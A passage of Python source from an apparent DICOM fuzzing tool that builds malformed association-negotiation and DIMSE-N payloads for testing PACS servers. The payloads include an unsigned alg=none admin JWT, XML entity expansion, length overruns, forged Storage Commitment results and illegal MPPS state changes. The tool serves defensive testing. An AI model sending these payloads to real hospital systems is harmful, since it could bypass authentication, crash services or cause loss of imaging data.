                'user-identity-authentication', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_USERNAME_PASSCODE,
                bug_class='authentication-bypass'),
        )

    @staticmethod
    def user_identity_primary_length_lie() -> AttackResult:
        """Primary field length declares far more than the bytes that follow."""
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_USERNAME, b'admin', declared_primary_len=0xFFFF))
        return AttackResult(
            name='negotiation_user_identity_primary_length_lie',
            category='negotiation',
            payload=payload,
            description='User Identity primary field declares 65535 bytes, 5 present',
            expected_behavior='Target must bound the declared length by the '
                              'remaining sub-item bytes before reading',
            metadata=_negotiation_metadata(
                'user-identity-length-handling', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_USERNAME,
                declared_length=0xFFFF, actual_length=5,
                bug_class='length-vs-content-mismatch'),
        )

    @staticmethod
    def user_identity_secondary_length_lie() -> AttackResult:
        """Secondary (passcode) field length overruns the sub-item."""
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_USERNAME_PASSCODE, b'admin', b'pw',
            declared_secondary_len=0x7FFF))
        return AttackResult(
            name='negotiation_user_identity_secondary_length_lie',
            category='negotiation',
            payload=payload,
            description='User Identity passcode field declares 32767 bytes, 2 present',
            expected_behavior='Target must bound the passcode read by the '
                              'sub-item length',
            metadata=_negotiation_metadata(
                'user-identity-length-handling', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_USERNAME_PASSCODE,
                declared_length=0x7FFF, actual_length=2,
                bug_class='length-vs-content-mismatch'),
        )

    @staticmethod
    def user_identity_oversized_username(size: int = 8192) -> AttackResult:
        """Username far longer than any deployment expects."""
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_USERNAME, b'A' * size))
        return AttackResult(
            name='negotiation_user_identity_oversized_username',
            category='negotiation',
            payload=payload,
            description=f'User Identity username of {size} bytes',
            expected_behavior='Target should reject or bound an oversized '
                              'identity without a fixed-size copy',
            metadata=_negotiation_metadata(
                'user-identity-length-handling', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_USERNAME, size=size,
                bug_class='unbounded-copy'),
        )

    @staticmethod
    def user_identity_undefined_type(identity_type: int = 0xFF) -> AttackResult:
        """Identity type outside the values PS3.7 D.3.3.7.1 defines."""
        payload = _negotiation_rq(_user_identity_bytes(identity_type, b'probe'))
        return AttackResult(
            name='negotiation_user_identity_undefined_type',
            category='negotiation',
            payload=payload,
            description=f'User Identity type {identity_type:#x} is not defined in PS3.7',
            expected_behavior='Target should reject an unknown identity type '
                              'rather than dispatch on it',
            metadata=_negotiation_metadata(
                'user-identity-type-dispatch', _ITEM_USER_IDENTITY_RQ,
                identity_type=identity_type, bug_class='unvalidated-type-dispatch'),
        )

    @staticmethod
    def user_identity_kerberos_garbage() -> AttackResult:
        """Kerberos identity type carrying bytes that are not a service ticket."""
        ticket = b'\x6e\x82\xff\xff' + b'\x00\x01\x02\x03' * 32
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_KERBEROS, ticket))
        return AttackResult(
            name='negotiation_user_identity_kerberos_garbage',
            category='negotiation',
            payload=payload,
            description='User Identity type 3 with a malformed Kerberos service ticket '
                        '(ASN.1 tag with an oversized length)',
            expected_behavior='Ticket parsing must fail closed without reading '
                              'past the supplied bytes',
            metadata=_negotiation_metadata(
                'user-identity-ticket-parser', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_KERBEROS,
                bug_class='asn1-length-handling'),
        )

    @staticmethod
    def user_identity_saml_entity_expansion() -> AttackResult:
        """SAML identity whose assertion is an XML entity-expansion document.

        Type 4 feeds attacker bytes straight to an XML parser. This is the
        classic reachability probe for a parser left with entity resolution
        enabled; the entity here is internal and inert.
        """
        assertion = (
            b'<?xml version="1.0"?>'
            b'<!DOCTYPE Assertion ['
            b'<!ENTITY a "AAAAAAAAAA">'
            b'<!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
            b'<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">'
            b']>'
            b'<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion">&c;</Assertion>'
        )
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_SAML, assertion))
        return AttackResult(
            name='negotiation_user_identity_saml_entity_expansion',
            category='negotiation',
            payload=payload,
            description='User Identity type 4 with a SAML assertion declaring '
                        'nested internal XML entities',
            expected_behavior='XML parsing must run with entity expansion and '
                              'external entity resolution disabled',
            metadata=_negotiation_metadata(
                'user-identity-xml-parser', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_SAML,
                bug_class='xml-entity-expansion',
                expansion_factor=1000),
        )

    @staticmethod
    def user_identity_jwt_alg_none() -> AttackResult:
        """JWT identity with alg=none and no signature segment."""
        header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b'=')
        claims = base64.urlsafe_b64encode(
            b'{"sub":"c-scare","iss":"c-scare","admin":true}').rstrip(b'=')
        token = header + b'.' + claims + b'.'
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_JWT, token))
        return AttackResult(
            name='negotiation_user_identity_jwt_alg_none',
            category='negotiation',
            payload=payload,
            description='User Identity type 5 with an unsigned alg=none JWT',
            expected_behavior='Target must reject alg=none and require a '
                              'verified signature before accepting the identity',
            metadata=_negotiation_metadata(
                'user-identity-jwt-verification', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_JWT,
                bug_class='signature-verification-bypass'),
        )

    # -------------------------------------------------------------------------
    # Extended negotiation, role selection, async window
    # -------------------------------------------------------------------------

    @staticmethod
    def extended_negotiation_oversized_app_info(size: int = 4096) -> AttackResult:
        """SOP Class Extended Negotiation with oversized application information."""
        sop = CT_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii')
        body = struct.pack('!H', len(sop)) + sop + b'\xFF' * size
        payload = _negotiation_rq(raw_item(_ITEM_SOP_EXTENDED_NEGOTIATION, body))
        return AttackResult(
            name='negotiation_extended_oversized_app_info',
            category='negotiation',
            payload=payload,
            description=f'SOP Class Extended Negotiation with {size} bytes of '
                        'service-class application information',
            expected_behavior='Target should bound the application-information '
                              'field against the sub-item length',
            metadata=_negotiation_metadata(
                'extended-negotiation', _ITEM_SOP_EXTENDED_NEGOTIATION,
                size=size, bug_class='unbounded-copy'),
        )

    @staticmethod
    def extended_negotiation_uid_length_overrun() -> AttackResult:
        """Extended negotiation SOP Class UID length overruns the sub-item."""
        sop = CT_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii')
        body = struct.pack('!H', 0xFFFF) + sop + b'\x01'
        payload = _negotiation_rq(raw_item(_ITEM_SOP_EXTENDED_NEGOTIATION, body))
        return AttackResult(
            name='negotiation_extended_uid_length_overrun',
            category='negotiation',
            payload=payload,
            description='SOP Class Extended Negotiation UID length declares 65535 '
                        f'bytes, {len(sop)} present',
            expected_behavior='Target must clamp the UID length to the sub-item '
                              'before slicing',
            metadata=_negotiation_metadata(
                'extended-negotiation', _ITEM_SOP_EXTENDED_NEGOTIATION,
                declared_length=0xFFFF, actual_length=len(sop),
                bug_class='length-vs-content-mismatch'),
        )

    @staticmethod
    def role_selection_unnegotiated_sop_class() -> AttackResult:
        """Role selection naming a SOP class no presentation context offered."""
        sop = MR_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii')
        body = struct.pack('!H', len(sop)) + sop + b'\x01\x01'
        payload = _negotiation_rq(
            raw_item(_ITEM_ROLE_SELECTION, body),
            abstract_syntax=CT_IMAGE_STORAGE_SOP_CLASS_UID)
        return AttackResult(
            name='negotiation_role_selection_unnegotiated_sop_class',
            category='negotiation',
            payload=payload,
            description='SCP/SCU Role Selection references a SOP class absent '
                        'from every presentation context',
            expected_behavior='Target should ignore or reject role selection for '
                              'an unoffered abstract syntax, not index on it',
            metadata=_negotiation_metadata(
                'role-selection', _ITEM_ROLE_SELECTION,
                bug_class='unmatched-lookup'),
        )

    @staticmethod
    def role_selection_both_roles_set() -> AttackResult:
        """Role selection claiming both SCU and SCP roles for one SOP class."""
        sop = CT_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii')
        body = struct.pack('!H', len(sop)) + sop + b'\x01\x01'
        payload = _negotiation_rq(raw_item(_ITEM_ROLE_SELECTION, body))
        return AttackResult(
            name='negotiation_role_selection_both_roles_set',
            category='negotiation',
            payload=payload,
            description='SCP/SCU Role Selection sets both SCU and SCP roles, '
                        'inviting the target to act as SCP on its own request',
            expected_behavior='Target should resolve roles to a single supported '
                              'direction before any data transfer',
            metadata=_negotiation_metadata(
                'role-selection', _ITEM_ROLE_SELECTION,
                bug_class='role-confusion'),
        )

    @staticmethod
    def async_window_zero_operations() -> AttackResult:
        """Asynchronous Operations Window advertising a zero-sized window."""
        body = struct.pack('!HH', 0, 0)
        payload = _negotiation_rq(raw_item(_ITEM_ASYNC_OPERATIONS_WINDOW, body))
        return AttackResult(
            name='negotiation_async_window_zero_operations',
            category='negotiation',
            payload=payload,
            description='Asynchronous Operations Window invokes 0 and performs 0',
            expected_behavior='Target should clamp to at least one outstanding '
                              'operation rather than deadlock or divide by the window',
            metadata=_negotiation_metadata(
                'async-operations-window', _ITEM_ASYNC_OPERATIONS_WINDOW,
                bug_class='zero-window-deadlock'),
        )

    @staticmethod
    def duplicate_user_identity_items() -> AttackResult:
        """Two User Identity sub-items in one A-ASSOCIATE-RQ.

        PS3.7 D.3.3.7 allows one. Which one a target binds decides whose
        identity the association runs as, so a target that keeps the first for
        authorization but the last for logging is auditing the wrong principal.
        """
        first = _user_identity_bytes(USER_IDENTITY_USERNAME, b'lowpriv')
        second = _user_identity_bytes(USER_IDENTITY_USERNAME, b'admin')
        payload = _negotiation_rq(first + second)
        return AttackResult(
            name='negotiation_duplicate_user_identity_items',
            category='negotiation',
            payload=payload,
            description='A-ASSOCIATE-RQ carries two User Identity sub-items '
                        "('lowpriv' then 'admin')",
            expected_behavior='Target should reject a duplicated User Identity '
                              'item; authorization and audit must never bind '
                              'different ones',
            metadata=_negotiation_metadata(
                'user-identity-duplication', _ITEM_USER_IDENTITY_RQ,
                identities=['lowpriv', 'admin'],
                bug_class='duplicate-item-precedence'),
        )

    @staticmethod
    def user_information_item_length_overrun() -> AttackResult:
        """A user-information sub-item whose length runs past the PDU."""
        body = struct.pack('!I', 16384)
        oversized = bytes([_ITEM_MAX_LENGTH, 0]) + struct.pack('!H', 0xFFFF) + body
        payload = _negotiation_rq(oversized)
        return AttackResult(
            name='negotiation_user_information_item_length_overrun',
            category='negotiation',
            payload=payload,
            description='Maximum Length sub-item declares 65535 bytes inside a '
                        'PDU that is far shorter',
            expected_behavior='Sub-item walking must stop at the PDU boundary',
            metadata=_negotiation_metadata(
                'user-information-item-walk', _ITEM_MAX_LENGTH,
                declared_length=0xFFFF, actual_length=len(body),
                bug_class='item-walk-overrun'),
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every association-negotiation attack payload."""
        yield cls.user_identity_empty_credentials()
        yield cls.user_identity_primary_length_lie()
        yield cls.user_identity_secondary_length_lie()
        yield cls.user_identity_oversized_username()
        yield cls.user_identity_undefined_type()
        yield cls.user_identity_kerberos_garbage()
        yield cls.user_identity_saml_entity_expansion()
        yield cls.user_identity_jwt_alg_none()
        yield cls.duplicate_user_identity_items()
        yield cls.extended_negotiation_oversized_app_info()
        yield cls.extended_negotiation_uid_length_overrun()
        yield cls.role_selection_unnegotiated_sop_class()
        yield cls.role_selection_both_roles_set()
        yield cls.async_window_zero_operations()
        yield cls.user_information_item_length_overrun()


# =============================================================================
# DIMSE-N Attacks - normalized services: MPPS, Storage Commitment (PS3.7 10.1)
# =============================================================================

def _n_pdata_bytes(command_pkt, dataset: Optional[bytes] = None,
                   context_id: int = 1) -> bytes:
    """Wrap a DIMSE-N command (and optional data set) in one P-DATA-TF."""
    pdv_items = [PresentationDataValueItem(
        context_id=context_id, is_last=1, is_command=1, data=raw(command_pkt),
    )]
    if dataset is not None:
        pdv_items.append(PresentationDataValueItem(
            context_id=context_id, is_last=1, is_command=0, data=dataset,
        ))
    return raw(DICOM() / P_DATA_TF(pdv_items=pdv_items))


def _n_service_sequence(command_pkt,
                        sop_class_uid: str,
                        dataset: Optional[bytes] = None,
                        called_ae: str = 'MPPSSCP') -> Tuple[bytes, List[bytes]]:
    """A-ASSOCIATE-RQ || DIMSE-N P-DATA-TF || A-RELEASE-RQ."""
    assoc = raw_associate_rq(called_ae, 'C-SCARE-FZ', sop_class_uid)
    pdata = _n_pdata_bytes(command_pkt, dataset)
    release = raw_release_rq()
    steps = [assoc, pdata, release]
    return b''.join(steps), steps


def _dimse_n_metadata(service: str, command: str, **extra) -> Dict[str, Any]:
    metadata = {
        'service_class': service,
        'dimse_command': command,
        'target_role': 'scp-server',
        'delivery': 'dicom-sequence',
        'reference': 'PS3.4 Annex F (MPPS) / Annex J (Storage Commitment)',
    }
    metadata.update(extra)
    return metadata


class DimseNAttacks:
    """
    DIMSE-N normalized service abuse: MPPS and Storage Commitment.

    The C-services (STORE/FIND/MOVE/GET) get almost all the testing attention,
    but a PACS that supports worklists also speaks N-CREATE/N-SET for Modality
    Performed Procedure Step and N-ACTION/N-EVENT-REPORT for Storage
    Commitment. Those handlers are usually newer, less exercised, and — unlike
    C-STORE — they mutate *workflow state* rather than just storing an object,
    so the interesting failures are logic failures: unauthorized state
    transitions, forged transaction identity, and unsolicited results.

    Each payload is a full A-ASSOCIATE-RQ / P-DATA-TF / A-RELEASE-RQ sequence
    in ``metadata['steps']``; deliver with ``deliver.send_sequence``.
    """

    _MPPS_INSTANCE = '1.2.826.0.1.3680043.10.543.700.1'

    @staticmethod
    def _mpps_dataset(status: str, extra: Optional[List[Element]] = None) -> bytes:
        ds = Dataset()
        ds = ds / Element(0x0040, 0x0252, 'CS', status)   # Performed Procedure Step Status
        ds = ds / Element(0x0040, 0x0253, 'SH', 'C-SCARE')  # PPS ID
        ds = ds / Element(0x0008, 0x0060, 'CS', 'OT')
        for element in (extra or []):
            ds = ds / element
        return ds.encode(implicit_vr=True)

    # -------------------------------------------------------------------------
    # Modality Performed Procedure Step (PS3.4 Annex F)
    # -------------------------------------------------------------------------

    @classmethod
    def mpps_ncreate_dataset_flag_without_data(cls) -> AttackResult:
        """N-CREATE says a data set follows, then sends none.

        MPPS N-CREATE is meaningless without its attribute list, so a handler
        that trusts Command Data Set Type reaches its attribute lookup with
        nothing behind it.
        """
        cmd = N_CREATE_RQ(
            affected_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=1,
            data_set_type=0x0102,      # a data set is present
            affected_sop_instance_uid=cls._MPPS_INSTANCE,
        )
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID, dataset=None)
        return AttackResult(
            name='dimse_n_mpps_ncreate_dataset_flag_without_data',
            category='dimse_n',
            payload=payload,
            description='MPPS N-CREATE-RQ declares a data set but sends only the command',
            expected_behavior='SCP should fail the operation rather than read an '
                              'absent attribute list',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-CREATE-RQ', steps=steps,
                bug_class='command-vs-dataset-mismatch',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def mpps_nset_unknown_instance(cls) -> AttackResult:
        """N-SET against an MPPS instance that was never created."""
        cmd = N_SET_RQ(
            requested_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=2,
            data_set_type=0x0102,
            requested_sop_instance_uid='1.2.826.0.1.3680043.10.543.700.999',
        )
        dataset = cls._mpps_dataset('COMPLETED')
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID, dataset)
        return AttackResult(
            name='dimse_n_mpps_nset_unknown_instance',
            category='dimse_n',
            payload=payload,
            description='MPPS N-SET-RQ updates a Performed Procedure Step that '
                        'no N-CREATE ever established',
            expected_behavior='SCP should return "no such object instance" '
                              '(0x0112), not create or update state',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-SET-RQ', steps=steps,
                bug_class='missing-instance-check',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def mpps_nset_reopen_completed_step(cls) -> AttackResult:
        """N-SET moving a COMPLETED procedure step back to IN PROGRESS.

        PS3.4 F.7.2 makes COMPLETED and DISCONTINUED final. A step that can be
        reopened lets a caller rewrite the performed-procedure record that
        billing and audit read from.
        """
        cmd = N_SET_RQ(
            requested_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=3,
            data_set_type=0x0102,
            requested_sop_instance_uid=cls._MPPS_INSTANCE,
        )
        dataset = cls._mpps_dataset('IN PROGRESS')
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID, dataset)
        return AttackResult(
            name='dimse_n_mpps_nset_reopen_completed_step',
            category='dimse_n',
            payload=payload,
            description='MPPS N-SET-RQ sets Performed Procedure Step Status back '
                        'to IN PROGRESS',
            expected_behavior='SCP must refuse to leave a COMPLETED or '
                              'DISCONTINUED step (PS3.4 F.7.2)',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-SET-RQ', steps=steps,
                bug_class='illegal-state-transition',
                target_field='(0040,0252) Performed Procedure Step Status',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def mpps_nset_final_state_undefined_value(cls) -> AttackResult:
        """N-SET with a Performed Procedure Step Status outside the enum."""
        cmd = N_SET_RQ(
            requested_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=4,
            data_set_type=0x0102,
            requested_sop_instance_uid=cls._MPPS_INSTANCE,
        )
        dataset = cls._mpps_dataset('C-SCARE-UNDEF')
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID, dataset)
        return AttackResult(
            name='dimse_n_mpps_nset_undefined_status',
            category='dimse_n',
            payload=payload,
            description='MPPS N-SET-RQ carries a Performed Procedure Step Status '
                        'outside the defined enumeration',
            expected_behavior='SCP should reject an undefined enumerated value '
                              'rather than store or dispatch on it',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-SET-RQ', steps=steps,
                bug_class='unvalidated-enumerated-value',
                target_field='(0040,0252) Performed Procedure Step Status',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def mpps_ncreate_duplicate_instance(cls) -> AttackResult:
        """Two N-CREATEs claiming the same Affected SOP Instance UID."""
        dataset = cls._mpps_dataset('IN PROGRESS')
        assoc = raw_associate_rq('MPPSSCP', 'C-SCARE-FZ', MPPS_SOP_CLASS_UID)
        first = _n_pdata_bytes(N_CREATE_RQ(
            affected_sop_class_uid=MPPS_SOP_CLASS_UID, message_id=5,
            data_set_type=0x0102,
            affected_sop_instance_uid=cls._MPPS_INSTANCE), dataset)
        second = _n_pdata_bytes(N_CREATE_RQ(
            affected_sop_class_uid=MPPS_SOP_CLASS_UID, message_id=6,
            data_set_type=0x0102,
            affected_sop_instance_uid=cls._MPPS_INSTANCE), dataset)
        steps = [assoc, first, second, raw_release_rq()]
        return AttackResult(
            name='dimse_n_mpps_ncreate_duplicate_instance',
            category='dimse_n',
            payload=b''.join(steps),
            description='Two MPPS N-CREATE-RQs claim the same SOP Instance UID '
                        'in one association',
            expected_behavior='SCP should reject the second with "duplicate SOP '
                              'instance" (0x0111) rather than overwrite the first',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-CREATE-RQ', steps=steps,
                bug_class='duplicate-instance-overwrite',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    # -------------------------------------------------------------------------
    # Storage Commitment Push Model (PS3.4 Annex J)
    # -------------------------------------------------------------------------

    @staticmethod
    def _commitment_dataset(transaction_uid: str,
                            ref_sop_class_uid: str,
                            ref_sop_instance_uid: str) -> bytes:
        """Build a PS3.4 Table J.3-1 / J.3-2 Storage Commitment dataset.

        (0008,1199) Referenced SOP Sequence must contain an Item (FFFE,E000)
        holding (0008,1150) Referenced SOP Class UID and (0008,1155) Referenced
        SOP Instance UID; placing them at the top level leaves the sequence
        empty so an SCP sees zero requested instances.
        """
        item_ds = Dataset()
        item_ds = item_ds / Element(0x0008, 0x1150, 'UI', ref_sop_class_uid)
        item_ds = item_ds / Element(0x0008, 0x1155, 'UI', ref_sop_instance_uid)
        item_body = item_ds.encode(implicit_vr=True)
        seq_item = struct.pack('<HHI', 0xFFFE, 0xE000, len(item_body)) + item_body

        ds = Dataset()
        ds = ds / Element(0x0008, 0x1195, 'UI', transaction_uid)
        ds = ds / Element.raw(tag=0x00081199, vr='SQ', value=seq_item,
                              length=len(seq_item))
        return ds.encode(implicit_vr=True)

    @classmethod
    def storage_commitment_naction_unstored_instances(cls) -> AttackResult:
        """Commitment request naming instances the SCP never received.

        The SCP must answer with a Failed SOP Sequence. One that reports
        success for objects it does not hold gives the SCU permission to
        delete its only copy.
        """
        dataset = cls._commitment_dataset(
            '1.2.826.0.1.3680043.10.543.701.1',
            CT_IMAGE_STORAGE_SOP_CLASS_UID,
            '1.2.826.0.1.3680043.10.543.701.404',
        )
        cmd = N_ACTION_RQ(
            requested_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=7,
            data_set_type=0x0102,
            requested_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
            action_type_id=1,
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, dataset,
            called_ae='COMMITSCP')
        return AttackResult(
            name='dimse_n_storage_commitment_unstored_instances',
            category='dimse_n',
            payload=payload,
            description='Storage Commitment N-ACTION-RQ requests commitment for '
                        'a SOP Instance the SCP never stored',
            expected_behavior='SCP must report the instance in the Failed SOP '
                              'Sequence, never as committed',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-ACTION-RQ', steps=steps,
                bug_class='false-commitment',
                target_field='(0008,1199) Referenced SOP Sequence',
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    @classmethod
    def storage_commitment_naction_invalid_action_type(cls) -> AttackResult:
        """Commitment N-ACTION with an action type PS3.4 J does not define."""
        cmd = N_ACTION_RQ(
            requested_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=8,
            data_set_type=0x0101,           # no data set
            requested_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
            action_type_id=0xFFFF,
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, called_ae='COMMITSCP')
        return AttackResult(
            name='dimse_n_storage_commitment_invalid_action_type',
            category='dimse_n',
            payload=payload,
            description='Storage Commitment N-ACTION-RQ uses Action Type ID '
                        '0xFFFF (only 1 is defined)',
            expected_behavior='SCP should return "no such action type" (0x0123) '
                              'without indexing an action table on it',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-ACTION-RQ', steps=steps,
                bug_class='unvalidated-type-dispatch',
                action_type_id=0xFFFF,
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    @classmethod
    def storage_commitment_unsolicited_event_report(cls) -> AttackResult:
        """N-EVENT-REPORT pushed without any prior N-ACTION request.

        Commitment results normally arrive on a *separate* association from
        the SCP. An implementation that accepts a result it never asked for
        can be told that objects are safely committed by any peer that can
        reach its listening port.
        """
        dataset = cls._commitment_dataset(
            '1.2.826.0.1.3680043.10.543.701.2',
            CT_IMAGE_STORAGE_SOP_CLASS_UID,
            '1.2.826.0.1.3680043.10.543.701.7',
        )
        cmd = N_EVENT_REPORT_RQ(
            affected_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=9,
            data_set_type=0x0102,
            affected_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
            event_type_id=1,                # 1 = Storage Commitment Request Successful
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, dataset,
            called_ae='COMMITSCU')
        return AttackResult(
            name='dimse_n_storage_commitment_unsolicited_event_report',
            category='dimse_n',
            payload=payload,
            description='Unsolicited Storage Commitment N-EVENT-REPORT-RQ reports '
                        'success for a Transaction UID the receiver never issued',
            expected_behavior='Receiver must correlate the Transaction UID to an '
                              'outstanding request it made, and ignore the rest',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-EVENT-REPORT-RQ', steps=steps,
                bug_class='unsolicited-result-acceptance',
                target_field='(0008,1195) Transaction UID',
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    @classmethod
    def storage_commitment_event_report_invalid_event_type(cls) -> AttackResult:
        """Commitment N-EVENT-REPORT with an event type outside PS3.4 J."""
        cmd = N_EVENT_REPORT_RQ(
            affected_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=10,
            data_set_type=0x0101,
            affected_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
            event_type_id=0xFFFF,
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, called_ae='COMMITSCU')
        return AttackResult(
            name='dimse_n_storage_commitment_invalid_event_type',
            category='dimse_n',
            payload=payload,
            description='Storage Commitment N-EVENT-REPORT-RQ uses Event Type ID '
                        '0xFFFF (only 1 and 2 are defined)',
            expected_behavior='Receiver should return "no such event type" '
                              '(0x0113) without indexing on the value',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-EVENT-REPORT-RQ', steps=steps,
                bug_class='unvalidated-type-dispatch',
                event_type_id=0xFFFF,
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    # -------------------------------------------------------------------------
    # Generic normalized-service handling
    # -------------------------------------------------------------------------

    @classmethod
    def n_get_attribute_list_bomb(cls, count: int = 8192) -> AttackResult:
        """N-GET whose Attribute Identifier List repeats one tag ``count`` times.

        (0000,1005) is VR AT with VM 1-n, so a long list is legal encoding.
        The question is whether the SCP bounds the list before allocating a
        result per requested attribute.
        """
        cmd = N_GET_RQ(
            requested_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=11,
            data_set_type=0x0101,
            requested_sop_instance_uid=cls._MPPS_INSTANCE,
            attribute_identifier_list=[(0x0040, 0x0252)] * count,
        )
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID)
        return AttackResult(
            name='dimse_n_get_attribute_list_bomb',
            category='dimse_n',
            payload=payload,
            description=f'N-GET-RQ Attribute Identifier List repeats one tag {count} times',
            expected_behavior='SCP should bound the requested attribute list '
                              'before allocating per-attribute state',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-GET-RQ', steps=steps,
                bug_class='unbounded-value-multiplicity',
                target_field='(0000,1005) Attribute Identifier List',
                requested_attribute_count=count,
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def n_delete_well_known_instance(cls) -> AttackResult:
        """N-DELETE aimed at the well-known Storage Commitment SOP instance.

        1.2.840.10008.1.20.1.1 is fixed by the standard and is not a
        deletable object; an SCP that routes it into a generic instance-delete
        path can lose the commitment service for every peer.
        """
        cmd = N_DELETE_RQ(
            requested_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=12,
            data_set_type=0x0101,
            requested_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, called_ae='COMMITSCP')
        return AttackResult(
            name='dimse_n_delete_well_known_instance',
            category='dimse_n',
            payload=payload,
            description='N-DELETE-RQ targets the well-known Storage Commitment '
                        'SOP Instance 1.2.840.10008.1.20.1.1',
            expected_behavior='SCP must refuse to delete a standard well-known '
                              'SOP instance',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-DELETE-RQ', steps=steps,
                bug_class='well-known-instance-deletion',
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every DIMSE-N normalized-service attack payload."""
        yield cls.mpps_ncreate_dataset_flag_without_data()
        yield cls.mpps_nset_unknown_instance()
        yield cls.mpps_nset_reopen_completed_step()
        yield cls.mpps_nset_final_state_undefined_value()
        yield cls.mpps_ncreate_duplicate_instance()
        yield cls.storage_commitment_naction_unstored_instances()
        yield cls.storage_commitment_naction_invalid_action_type()
        yield cls.storage_commitment_unsolicited_event_report()
        yield cls.storage_commitment_event_report_invalid_event_type()
        yield cls.n_get_attribute_list_bomb()
        yield cls.n_delete_well_known_instance()


class CVEAttacks:
    """
    CVE-specific test cases organized by CVE number.
    
    Each method generates one or more AttackResult objects that reproduce
    the conditions described in the CVE.
    """

    @staticmethod
    def _dimse_ui(group: int, elem: int, uid: str) -> bytes:
        value = uid.encode('ascii', errors='replace')
        if len(value) % 2:
            value += b'\x00'
        return struct.pack('<HHI', group, elem, len(value)) + value

    @staticmethod
    def _dimse_us(group: int, elem: int, value: int) -> bytes:
        return struct.pack('<HHI', group, elem, 2) + struct.pack('<H', value & 0xFFFF)

    @staticmethod
    def _dimse_ul(group: int, elem: int, value: int) -> bytes:
        return struct.pack('<HHII', group, elem, 4, value & 0xFFFFFFFF)

    @classmethod
    def _c_find_rq_command(cls, sop_class_uid: str, message_id: int = 1) -> bytes:
        body = b''.join([
            cls._dimse_ui(0x0000, 0x0002, sop_class_uid),
            cls._dimse_us(0x0000, 0x0100, 0x0020),
            cls._dimse_us(0x0000, 0x0110, message_id),
            cls._dimse_us(0x0000, 0x0700, 0x0002),
            cls._dimse_us(0x0000, 0x0800, 0x0001),
        ])
        return cls._dimse_ul(0x0000, 0x0000, len(body)) + body

    @classmethod
    def _c_move_rq_command(cls, sop_class_uid: str,
                           move_destination: str = 'C_SCARE',
